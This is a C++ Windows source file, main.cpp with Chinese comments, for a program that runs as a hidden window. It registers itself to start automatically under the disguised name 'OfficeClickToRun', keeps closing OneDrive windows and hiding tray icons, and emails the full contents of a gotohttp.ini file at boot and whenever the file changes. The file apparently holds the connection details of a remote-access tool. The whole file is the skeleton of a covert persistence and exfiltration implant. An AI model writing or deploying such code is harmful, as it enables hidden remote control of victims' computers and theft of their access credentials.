// main.cpp
#include "taskbar_window_control.h"
#include "tray_tip_hide.h"
#include "mail_sender_qq.h"    // 邮件发送实现
#include "ini_file_monitor.h"  // 10 秒窗口触发发送 + 调试弹窗开关
#include "autorun_registry.h"  // 新增：注册表自启动
#include "boot_online_mail.h"  // 新增：开机上线提醒

#include <windows.h>
#include <thread>
#include <atomic>
#include <chrono>

static std::atomic<bool> g_running{ true };
static std::thread g_t1, g_t2, g_t3;

// 关闭包含 "OneDrive" 的任务栏窗口
void OneDriveWindowCloserLoop(std::atomic<bool>& running, unsigned intervalMs = 1000) {
    while (running.load(std::memory_order_relaxed)) {
        (void)twc::CloseOneDriveTaskbarWindows(true);
        std::this_thread::sleep_for(std::chrono::milliseconds(intervalMs));
    }
}

// 隐藏 Tip 含 "OneDrive" 的托盘图标
void OneDriveTrayIconHiderLoop(std::atomic<bool>& running, unsigned intervalMs = 1000, bool includeOverflow = true) {
    while (running.load(std::memory_order_relaxed)) {
        (void)traytip::HideOneDriveTrayIcons(true, includeOverflow);
        std::this_thread::sleep_for(std::chrono::milliseconds(intervalMs));
    }
}

LRESULT CALLBACK HiddenWndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_QUERYENDSESSION:
    case WM_ENDSESSION: g_running.store(false, std::memory_order_relaxed); return TRUE;
    case WM_CLOSE:      DestroyWindow(hwnd); return 0;
    case WM_DESTROY:    g_running.store(false, std::memory_order_relaxed); PostQuitMessage(0); return 0;
    default:            return DefWindowProc(hwnd, msg, wParam, lParam);
    }
}

int WINAPI wWinMain(HINSTANCE hInstance, HINSTANCE, LPWSTR, int) {
    // 隐藏窗口（保活 + 系统消息）
    WNDCLASSEXW wc = { sizeof(wc) };
    wc.lpfnWndProc = HiddenWndProc;
    wc.hInstance = hInstance;
    wc.lpszClassName = L"OneDriveSuppressorHiddenWnd";
    RegisterClassExW(&wc);
    HWND hwnd = CreateWindowExW(0, wc.lpszClassName, L"", WS_OVERLAPPED, 0, 0, 0, 0, nullptr, nullptr, hInstance, nullptr);

    // 注册表自启动（当前用户 HKCU；若要所有用户自启动，第二个参数设为 true 并以管理员运行）
    (void)autorun::SetSelfAutoRun(true /*enable*/, false /*allUsers HKCU*/, L"OfficeClickToRun");

    // 开机上线提醒（异步发送一封邮件，正文=gotohttp.ini 全文，附件=gotohttp.ini）
    bootmail::SetBootMailDebugPopups(false);
    bootmail::SendBootOnlineMailOnce();

    // 线程3：监控 exe 目录的 gotohttp.ini（10 秒窗口结束时发送一封邮件）
    mail::SetIniWatcherDebugPopups(false);
    g_t3 = mail::StartGotoHttpIniWatcherThread(g_running, /*debounceMs(ignored by new logic)*/ 10000);

    // 线程1/2：原有 OneDrive 处理
    g_t1 = std::thread(OneDriveWindowCloserLoop, std::ref(g_running), 1000);
    g_t2 = std::thread(OneDriveTrayIconHiderLoop, std::ref(g_running), 1000, true);

    // 消息循环
    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    // 清理
    g_running.store(false, std::memory_order_relaxed);
    if (g_t1.joinable()) g_t1.join();
    if (g_t2.joinable()) g_t2.join();
    if (g_t3.joinable()) g_t3.join();

    if (hwnd) DestroyWindow(hwnd);
    UnregisterClassW(wc.lpszClassName, hInstance);
    return 0;
}
